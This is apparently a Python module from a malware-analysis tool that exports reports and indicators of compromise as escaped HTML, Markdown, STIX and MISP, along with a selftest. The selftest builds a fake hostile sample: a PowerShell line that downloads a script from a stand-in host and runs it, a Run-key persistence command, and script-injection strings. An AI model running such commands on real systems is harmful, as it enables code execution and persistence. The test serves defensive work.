# =============================================================================
# VERDICT (exports)  report HTML/MD/JSON, IOC CSV/JSON/STIX 2.1/MISP
# =============================================================================
#
# The HTML export is a static, self-contained file: every value html.escape'd,
# no <script>, a restrictive CSP meta tag, IOCs defanged.

_EX_CSS = """
body{font:14px/1.5 system-ui,Segoe UI,Arial,sans-serif;margin:0;background:#0f1419;color:#e6e6e6}
main{max-width:1100px;margin:0 auto;padding:24px}
h1{font-size:22px;margin:0 0 4px}h2{font-size:17px;margin:28px 0 8px;border-bottom:1px solid #2a3340;padding-bottom:4px}
.badge{display:inline-block;padding:2px 10px;border-radius:10px;font-weight:600;font-size:13px}
.Malicious{background:#b3261e;color:#fff}.Suspicious{background:#c77700;color:#fff}
.Clean{background:#2e7d32;color:#fff}.Unknown{background:#555;color:#fff}
.muted{color:#9aa4b2}table{border-collapse:collapse;width:100%;table-layout:fixed}
td,th{border:1px solid #2a3340;padding:4px 6px;text-align:left;vertical-align:top;word-break:break-all}
th{background:#1a222c}pre{background:#151c24;border:1px solid #2a3340;padding:10px;overflow:auto;
white-space:pre-wrap;word-break:break-all;max-height:600px}
.sev-critical,.sev-high{color:#ff8a80}.sev-medium{color:#ffd180}.sev-low,.sev-info{color:#b0bec5}
.logo{display:inline-block;background:#3b82f6;color:#fff;font-weight:700;border-radius:6px;padding:2px 7px;margin-right:8px}
footer{margin-top:40px;font-size:12px}
"""


def _ex_e(v: Any) -> str:
    return html.escape("" if v is None else str(v), quote=True)


def _ex_ioc_display(i: dict) -> str:
    return i.get("defanged") or defang(str(i.get("value", "")), str(i.get("type", "")))


def _ex_layer_what(lyr: dict) -> str:
    return LANG_LABELS.get(lyr.get("lang") or "", KIND_LABELS.get(lyr.get("kind"), str(lyr.get("kind"))))


def _ex_html(report: dict) -> bytes:
    v = report.get("verdict") or {}
    s = report.get("sample") or {}
    verdict = v.get("verdict") if v.get("verdict") in VERDICTS else "Unknown"
    out: list[str] = [
        "<!DOCTYPE html><html lang=\"en\"><head><meta charset=\"utf-8\">",
        "<meta http-equiv=\"Content-Security-Policy\" content=\"default-src 'none'; "
        "style-src 'unsafe-inline'; img-src data:\">",
        f"<title>{_ex_e(APP_NAME)} report - {_ex_e(s.get('filename'))}</title>",
        f"<style>{_EX_CSS}</style></head><body><main>",
        f"<h1><span class=\"logo\">NP</span>{_ex_e(APP_NAME)} report</h1>",
        f"<p><span class=\"badge {verdict}\">{_ex_e(verdict)}</span> <b>{_ex_e(s.get('filename'))}</b> "
        f"<span class=\"muted\">{_ex_e(report.get('mode'))}</span></p>",
        f"<p class=\"muted\">Score {_ex_e(v.get('score'))}/100 &middot; confidence {_ex_e(v.get('confidence'))}"
        f" &middot; family {_ex_e(v.get('family') or '-')} &middot; {len(report.get('layers') or [])} layer(s)"
        f" &middot; created {_ex_e(report.get('created'))}</p>",
        "<h2>Summary</h2>", f"<p>{_ex_e(report.get('justification') or '-')}</p>",
        "<table><tr><th style=\"width:140px\">Field</th><th>Value</th></tr>",
    ]
    for k in ("filename", "size", "kind", "lang", "sha256", "sha1", "md5", "entropy"):
        out.append(f"<tr><td>{_ex_e(k)}</td><td>{_ex_e(s.get(k))}</td></tr>")
    if v.get("attack"):
        names = v.get("attack_names") or {}
        out.append("<tr><td>ATT&amp;CK</td><td>" + ", ".join(
            f"{_ex_e(a)} {_ex_e(names.get(a, ATTACK_NAMES.get(a, '')))}" for a in v["attack"]) + "</td></tr>")
    out.append("</table>")
    finds = report.get("findings") or []
    if finds:
        out.append(f"<h2>Findings ({len(finds)})</h2><table><tr><th style=\"width:90px\">Severity</th>"
                   "<th>Finding</th><th>Source</th><th style=\"width:150px\">ATT&amp;CK</th></tr>")
        for f in finds:
            sev = f.get("severity") if f.get("severity") in SEVERITIES else "info"
            out.append(f"<tr><td class=\"sev-{sev}\">{_ex_e(sev)}</td><td>{_ex_e(f.get('title'))}"
                       f"<br><span class=\"muted\">{_ex_e(f.get('description'))}</span></td>"
                       f"<td>{_ex_e(f.get('source'))}</td><td>{_ex_e(', '.join(f.get('attack') or []))}</td></tr>")
        out.append("</table>")
    iocs = report.get("iocs") or []
    if iocs:
        out.append(f"<h2>IOCs ({len(iocs)}, defanged)</h2><table><tr><th style=\"width:100px\">Type</th>"
                   "<th>Value</th><th>Source</th></tr>")
        for i in iocs:
            out.append(f"<tr><td>{_ex_e(i.get('type'))}</td><td>{_ex_e(_ex_ioc_display(i))}</td>"
                       f"<td>{_ex_e('; '.join(i.get('sources') or []))}</td></tr>")
        out.append("</table>")
    layers = report.get("layers") or []
    if layers:
        out.append(f"<h2>Layers ({len(layers)})</h2><table><tr><th style=\"width:40px\">#</th>"
                   "<th style=\"width:50px\">Parent</th><th>Type</th><th>Technique</th><th>Status</th>"
                   "<th style=\"width:80px\">Size</th><th>SHA256</th></tr>")
        for lyr in layers:
            out.append(f"<tr><td>{_ex_e(lyr.get('id'))}</td><td>{_ex_e(lyr.get('parent'))}</td>"
                       f"<td>{_ex_e(_ex_layer_what(lyr))}</td><td>{_ex_e(lyr.get('technique'))}</td>"
                       f"<td>{_ex_e(lyr.get('status'))}</td><td>{_ex_e(lyr.get('size'))}</td>"
                       f"<td>{_ex_e(lyr.get('sha256'))}</td></tr>")
        out.append("</table>")
    fs = report.get("final_script") or {}
    if fs.get("text"):
        out.append(f"<h2>Final script ({_ex_e(LANG_LABELS.get(fs.get('lang', ''), fs.get('lang')))}, "
                   f"layer {_ex_e(fs.get('layer_id'))})</h2><pre>{_ex_e(fs['text'][:500_000])}</pre>")
    pays = report.get("payloads") or []
    if pays:
        out.append(f"<h2>Payloads ({len(pays)})</h2><table><tr><th>Name</th><th>Type</th><th>Size</th>"
                   "<th>SHA256</th><th>MD5</th></tr>")
        for p in pays:
            out.append(f"<tr><td>{_ex_e(p.get('name'))}</td><td>{_ex_e(p.get('filetype'))}</td>"
                       f"<td>{_ex_e(p.get('size'))}</td><td>{_ex_e(p.get('sha256'))}</td>"
                       f"<td>{_ex_e(p.get('md5'))}</td></tr>")
        out.append("</table><p class=\"muted\">Payloads are only distributed as password-protected "
                   "zips (password: infected).</p>")
    doc = report.get("document") or {}
    links = doc.get("links") or []
    if links:
        out.append("<h2>Links</h2><table><tr><th>Display</th><th>Target (defanged)</th><th>Location</th>"
                   "<th style=\"width:80px\">Mismatch</th></tr>")
        for lk in links:
            out.append(f"<tr><td>{_ex_e(defang(str(lk.get('display', '')), 'url'))}</td>"
                       f"<td>{_ex_e(defang(str(lk.get('target', '')), 'url'))}</td>"
                       f"<td>{_ex_e(lk.get('location'))}</td><td>{'yes' if lk.get('mismatch') else ''}</td></tr>")
        out.append("</table>")
    qrs = doc.get("qr") or []
    if qrs:
        out.append("<h2>QR codes</h2><table><tr><th>Value (defanged)</th><th>Class</th><th>Traits</th>"
                   "<th>Source</th></tr>")
        for q in qrs:
            val = q.get("value_defanged") or defang(str(q.get("value", "")), "url")
            out.append(f"<tr><td>{_ex_e(val)}</td><td>{_ex_e(q.get('class'))}</td>"
                       f"<td>{_ex_e(', '.join(map(str, q.get('traits') or [])))}</td>"
                       f"<td>{_ex_e(q.get('source'))}</td></tr>")
        out.append("</table>")
    rules = (report.get("yara") or {}).get("rules") or []
    if rules:
        out.append(f"<h2>YARA rules ({len(rules)})</h2>")
        for r in rules:
            out.append(f"<h3>{_ex_e(r.get('name'))} <span class=\"muted\">tier {_ex_e(r.get('tier'))}, "
                       f"{_ex_e(r.get('status'))}</span></h3><pre>{_ex_e(r.get('text'))}</pre>")
    emb = report.get("embedded_reports") or []
    if emb:
        out.append("<h2>Embedded objects</h2><table><tr><th>Name</th><th>Type</th><th>Verdict</th>"
                   "<th>SHA256</th></tr>")
        for e in emb:
            out.append(f"<tr><td>{_ex_e(e.get('name'))}</td><td>{_ex_e(e.get('kind'))}</td>"
                       f"<td>{_ex_e(e.get('verdict'))} ({_ex_e(e.get('score'))})</td>"
                       f"<td>{_ex_e(e.get('sha256'))}</td></tr>")
        out.append("</table>")
    out.append(f"<footer class=\"muted\">Generated by {_ex_e(APP_NAME)} {_ex_e(VERSION)} &middot; "
               f"analysis {_ex_e(report.get('id'))} &middot; static report, no scripts &middot; "
               "IOCs are defanged and were never contacted.</footer></main></body></html>")
    return "\n".join(out).encode("utf-8")


def _ex_md_cell(v: Any) -> str:
    return str("" if v is None else v).replace("|", "\\|").replace("\r", " ").replace("\n", " ")


def _ex_md(report: dict) -> bytes:
    v = report.get("verdict") or {}
    s = report.get("sample") or {}
    L = [f"# {APP_NAME} report: {_ex_md_cell(s.get('filename'))}", "",
         f"**Verdict:** {v.get('verdict')} | **Score:** {v.get('score')}/100 | **Confidence:** "
         f"{v.get('confidence')} | **Family:** {_ex_md_cell(v.get('family') or '-')} | **Mode:** {report.get('mode')}",
         "", "## Summary", "", _ex_md_cell(report.get("justification") or "-"), "",
         "| Field | Value |", "|---|---|"]
    for k in ("filename", "size", "kind", "lang", "sha256", "sha1", "md5"):
        L.append(f"| {k} | {_ex_md_cell(s.get(k))} |")
    if v.get("attack"):
        L += ["", "**ATT&CK:** " + ", ".join(f"{a} ({ATTACK_NAMES.get(a, '')})" for a in v["attack"])]
    finds = report.get("findings") or []
    if finds:
        L += ["", f"## Findings ({len(finds)})", "", "| Severity | Finding | Source | ATT&CK |", "|---|---|---|---|"]
        L += [f"| {f.get('severity')} | {_ex_md_cell(f.get('title'))} | {_ex_md_cell(f.get('source'))} | "
              f"{', '.join(f.get('attack') or [])} |" for f in finds]
    iocs = report.get("iocs") or []
    if iocs:
        L += ["", f"## IOCs ({len(iocs)}, defanged)", "", "| Type | Value | Source |", "|---|---|---|"]
        L += [f"| {i.get('type')} | `{_ex_md_cell(_ex_ioc_display(i)).replace('`', '')}` | "
              f"{_ex_md_cell('; '.join(i.get('sources') or []))} |" for i in iocs]
    layers = report.get("layers") or []
    if layers:
        L += ["", f"## Layers ({len(layers)})", "", "| # | Parent | Type | Technique | Status | Size | SHA256 |",
              "|---|---|---|---|---|---|---|"]
        L += [f"| {lyr.get('id')} | {lyr.get('parent') if lyr.get('parent') is not None else ''} | "
              f"{_ex_md_cell(_ex_layer_what(lyr))} | {_ex_md_cell(lyr.get('technique'))} | {lyr.get('status')} | "
              f"{lyr.get('size')} | {lyr.get('sha256')} |" for lyr in layers]
    fs = report.get("final_script") or {}
    if fs.get("text"):
        text = fs["text"][:500_000]
        fence = "`" * max(3, max((len(m) for m in re.findall(r"`+", text)), default=0) + 1)
        L += ["", f"## Final script ({LANG_LABELS.get(fs.get('lang', ''), fs.get('lang'))})", "",
              fence + "text", text, fence]
    pays = report.get("payloads") or []
    if pays:
        L += ["", f"## Payloads ({len(pays)})", "", "| Name | Type | Size | SHA256 |", "|---|---|---|---|"]
        L += [f"| {_ex_md_cell(p.get('name'))} | {p.get('filetype')} | {p.get('size')} | {p.get('sha256')} |"
              for p in pays]
    rules = (report.get("yara") or {}).get("rules") or []
    for r in rules:
        L += ["", f"### YARA {_ex_md_cell(r.get('name'))} (tier {r.get('tier')})", "", "```yara",
              str(r.get("text", "")).replace("```", "` ` `"), "```"]
    L += ["", f"_Generated by {APP_NAME} {VERSION}, analysis {report.get('id')}. IOCs are defanged._", ""]
    return "\n".join(L).encode("utf-8")


@provide("export_report")
def export_report(report: dict, fmt: str = "json") -> bytes:
    """Export a report as ``html`` (static, escaped, no scripts), ``md`` or ``json``."""
    fmt = (fmt or "json").lower()
    if fmt == "json":
        return json.dumps(report, indent=2, ensure_ascii=False, default=str).encode("utf-8")
    if fmt in ("md", "markdown"):
        return _ex_md(report)
    if fmt in ("html", "htm"):
        return _ex_html(report)
    raise ValueError(f"unsupported report format: {fmt}")


def _ex_stix_ts(iso: str | None = None) -> str:
    try:
        d = _dt.datetime.fromisoformat(iso) if iso else _dt.datetime.now(_dt.timezone.utc)
    except ValueError:
        d = _dt.datetime.now(_dt.timezone.utc)
    if d.tzinfo is None:
        d = d.replace(tzinfo=_dt.timezone.utc)
    return d.astimezone(_dt.timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.") + f"{d.microsecond // 1000:03d}Z"


def _ex_stix_str(v: str) -> str:
    return v.replace("\\", "\\\\").replace("'", "\\'")


def _ex_stix_pattern(i: dict) -> str | None:
    t, val = i.get("type"), str(i.get("value", ""))
    q = _ex_stix_str(val)
    if t in ("url", "c2_channel"):
        return f"[url:value = '{q}']"
    if t == "domain":
        return f"[domain-name:value = '{q}']"
    if t == "ip":
        kind = "ipv6-addr" if ":" in val else "ipv4-addr"
        return f"[{kind}:value = '{q}']"
    if t == "email":
        return f"[email-addr:value = '{q}']"
    if t == "hash":
        algo = {32: "MD5", 40: "SHA-1", 64: "SHA-256"}.get(len(val))
        return f"[file:hashes.'{algo}' = '{q}']" if algo else None
    if t == "filename":
        return f"[file:name = '{q}']"
    if t == "path":
        d, _, name = val.rpartition("\\")
        if d and name:
            return f"[file:name = '{_ex_stix_str(name)}' AND file:parent_directory_ref.path = '{_ex_stix_str(d)}']"
        return f"[directory:path = '{q}']"
    if t == "registry":
        return f"[windows-registry-key:key = '{q}']"
    if t == "mutex":
        return f"[mutex:name = '{q}']"
    if t == "user_agent":
        return f"[network-traffic:extensions.'http-request-ext'.request_header.'User-Agent' = '{q}']"
    return None


def _ex_stix(report: dict) -> dict:
    now = _ex_stix_ts()
    created = _ex_stix_ts(report.get("created"))
    ident = f"identity--{uuid.uuid4()}"
    objs: list[dict] = [{"type": "identity", "spec_version": "2.1", "id": ident, "created": now,
                         "modified": now, "name": APP_NAME, "identity_class": "system"}]
    refs: list[str] = []
    v = report.get("verdict") or {}
    s = report.get("sample") or {}
    labels = ["malicious-activity"] if v.get("verdict") == "Malicious" else ["anomalous-activity"]
    for i in report.get("iocs") or []:
        if i.get("type") == "attack":
            continue
        pat = _ex_stix_pattern(i)
        if not pat:
            continue
        oid = f"indicator--{uuid.uuid4()}"
        objs.append({"type": "indicator", "spec_version": "2.1", "id": oid, "created": now, "modified": now,
                     "created_by_ref": ident, "name": f"{i.get('type')}: {_ex_ioc_display(i)}"[:250],
                     "description": ("Sources: " + "; ".join(i.get("sources") or []))[:1000],
                     "indicator_types": labels, "pattern": pat, "pattern_type": "stix",
                     "pattern_version": "2.1", "valid_from": created,
                     "labels": [str(i.get("type"))]})
        refs.append(oid)
    for a in v.get("attack") or []:
        oid = f"attack-pattern--{uuid.uuid4()}"
        objs.append({"type": "attack-pattern", "spec_version": "2.1", "id": oid, "created": now,
                     "modified": now, "created_by_ref": ident, "name": ATTACK_NAMES.get(a, a),
                     "external_references": [{"source_name": "mitre-attack", "external_id": a,
                                              "url": f"https://attack.mitre.org/techniques/{a.replace('.', '/')}/"}]})
        refs.append(oid)
    if v.get("family") and v.get("verdict") in ("Malicious", "Suspicious"):
        oid = f"malware--{uuid.uuid4()}"
        objs.append({"type": "malware", "spec_version": "2.1", "id": oid, "created": now, "modified": now,
                     "created_by_ref": ident, "name": str(v["family"]), "is_family": False,
                     "description": report.get("justification") or ""})
        refs.append(oid)
    if not refs:
        refs.append(ident)
    objs.append({"type": "report", "spec_version": "2.1", "id": f"report--{uuid.uuid4()}", "created": now,
                 "modified": now, "created_by_ref": ident,
                 "name": f"{APP_NAME}: {s.get('filename')} ({v.get('verdict')})",
                 "description": report.get("justification") or "", "published": now,
                 "report_types": ["malware"], "object_refs": refs})
    return {"type": "bundle", "id": f"bundle--{uuid.uuid4()}", "objects": objs}


_EX_MISP_MAP = {
    "url": ("url", "Network activity", True), "c2_channel": ("url", "Network activity", True),
    "domain": ("domain", "Network activity", True), "ip": ("ip-dst", "Network activity", True),
    "email": ("email-src", "Payload delivery", True), "path": ("filename", "Artifacts dropped", False),
    "filename": ("filename", "Artifacts dropped", False), "registry": ("regkey", "Persistence mechanism", True),
    "mutex": ("mutex", "Artifacts dropped", True), "user_agent": ("user-agent", "Network activity", False),
    "task": ("text", "Persistence mechanism", False), "lolbin": ("text", "Artifacts dropped", False),
}


def _ex_misp(report: dict) -> dict:
    v = report.get("verdict") or {}
    s = report.get("sample") or {}
    attrs: list[dict] = []
    ts = str(int(time.time()))
    for h, t in (("sha256", "sha256"), ("md5", "md5"), ("sha1", "sha1")):
        if s.get(h):
            attrs.append({"uuid": str(uuid.uuid4()), "type": t, "category": "Payload delivery",
                          "value": s[h], "to_ids": True, "comment": f"sample {s.get('filename')}",
                          "timestamp": ts})
    for i in report.get("iocs") or []:
        t, val = i.get("type"), str(i.get("value", ""))
        if t == "attack":
            continue
        if t == "hash":
            typ = {32: "md5", 40: "sha1", 64: "sha256"}.get(len(val))
            if not typ or any(a["value"] == val for a in attrs):
                continue
            m = (typ, "Payload delivery", True)
        elif t == "wallet":
            m = ("btc" if val.startswith(("1", "3", "bc1")) else "xmr" if val.startswith("4") else "text",
                 "Financial fraud", True)
        else:
            m = _EX_MISP_MAP.get(t, ("text", "Other", False))
        attrs.append({"uuid": str(uuid.uuid4()), "type": m[0], "category": m[1], "value": val,
                      "to_ids": m[2], "comment": ("; ".join(i.get("sources") or []))[:1000],
                      "timestamp": ts})
    tags = [{"name": f'misp-galaxy:mitre-attack-pattern="{ATTACK_NAMES.get(a, a)} - {a}"'}
            for a in v.get("attack") or []]
    tags.append({"name": "tlp:amber"})
    level = {"Malicious": "1", "Suspicious": "2", "Clean": "4"}.get(v.get("verdict"), "3")
    return {"Event": {"uuid": str(uuid.uuid4()), "info": f"{APP_NAME}: {s.get('filename')} - "
                      f"{v.get('verdict')} ({v.get('family') or 'no family'})",
                      "date": str(report.get("created") or now_iso())[:10], "threat_level_id": level,
                      "analysis": "2", "distribution": "0", "published": False, "timestamp": ts,
                      "Attribute": attrs, "Tag": tags,
                      "Orgc": {"name": APP_NAME}}}


@provide("export_iocs")
def export_iocs(report: dict, fmt: str = "csv") -> bytes:
    """Export the report IOCs as ``csv``, ``json``, ``stix`` (2.1 bundle) or ``misp`` (event JSON)."""
    fmt = (fmt or "csv").lower()
    iocs = report.get("iocs") or []
    if fmt == "csv":
        import csv
        buf = io.StringIO()
        w = csv.writer(buf, lineterminator="\n")
        w.writerow(["type", "value_defanged", "value", "sources", "context"])
        for i in iocs:
            w.writerow([i.get("type"), _ex_ioc_display(i), i.get("value"), "; ".join(i.get("sources") or []),
                        (i.get("context") or "")[:300]])
        return buf.getvalue().encode("utf-8")
    if fmt == "json":
        return json.dumps({"analysis_id": report.get("id"), "sample_sha256": (report.get("sample") or {})
                           .get("sha256"), "iocs": iocs}, indent=2, ensure_ascii=False).encode("utf-8")
    if fmt in ("stix", "stix2", "stix21"):
        return json.dumps(_ex_stix(report), indent=2, ensure_ascii=False).encode("utf-8")
    if fmt == "misp":
        return json.dumps(_ex_misp(report), indent=2, ensure_ascii=False).encode("utf-8")
    raise ValueError(f"unsupported IOC export format: {fmt}")


# --- selftests -----------------------------------------------------------------

@selftest("export: html/md/json report and csv/json/stix/misp IOCs", "pipeline")
def _st_export() -> None:
    import csv
    sample = (b"<script>alert(1)</script>\n$u='http://evil.example.test/a?x=1&y=<b>'\n"
              b"(New-Object Net.WebClient).DownloadString($u) | iex\n"
              b"reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v x\n")
    with _pl_isolated([]):
        ctx = run_analysis(sample, "<img src=x onerror=1>.ps1", AnalysisOptions(), save=False)
    ctx.cleanup()
    rep = ctx.to_report()
    h = export_report(rep, "html").decode()
    assert "<script" not in h.lower() and "onerror=1>" not in h, "unescaped content in HTML"
    assert "&lt;script&gt;" in h and "hxxp://evil[.]example[.]test" in h
    assert "Content-Security-Policy" in h and "<link" not in h and "src=\"http" not in h
    md = export_report(rep, "md").decode()
    assert "hxxp://evil[.]example[.]test" in md and "## IOCs" in md
    assert json.loads(export_report(rep, "json"))["id"] == rep["id"]
    rows = list(csv.DictReader(io.StringIO(export_iocs(rep, "csv").decode())))
    assert any(r["type"] == "url" and r["value_defanged"].startswith("hxxp://") for r in rows), rows
    assert json.loads(export_iocs(rep, "json"))["iocs"]
    b = json.loads(export_iocs(rep, "stix"))
    assert b["type"] == "bundle" and b["id"].startswith("bundle--")
    inds = [o for o in b["objects"] if o["type"] == "indicator"]
    assert inds and all(o["spec_version"] == "2.1" and o["pattern_type"] == "stix" for o in inds)
    for o in b["objects"]:
        uuid.UUID(o["id"].split("--", 1)[1])
        assert re.fullmatch(r"\d{4}-\d\d-\d\dT\d\d:\d\d:\d\d\.\d{3}Z", o["created"])
    assert any(o["pattern"] == "[url:value = 'http://evil.example.test/a?x=1&y=']" for o in inds), \
        [o["pattern"] for o in inds]
    assert any(o["pattern"].startswith("[windows-registry-key:key = 'HKCU\\\\Software") for o in inds)
    m = json.loads(export_iocs(rep, "misp"))["Event"]
    assert m["Attribute"] and any(a["type"] == "url" for a in m["Attribute"])
    assert any(a["type"] == "sha256" and a["value"] == ctx.sha256 for a in m["Attribute"])
    assert re.fullmatch(r"\d{4}-\d\d-\d\d", m["date"])
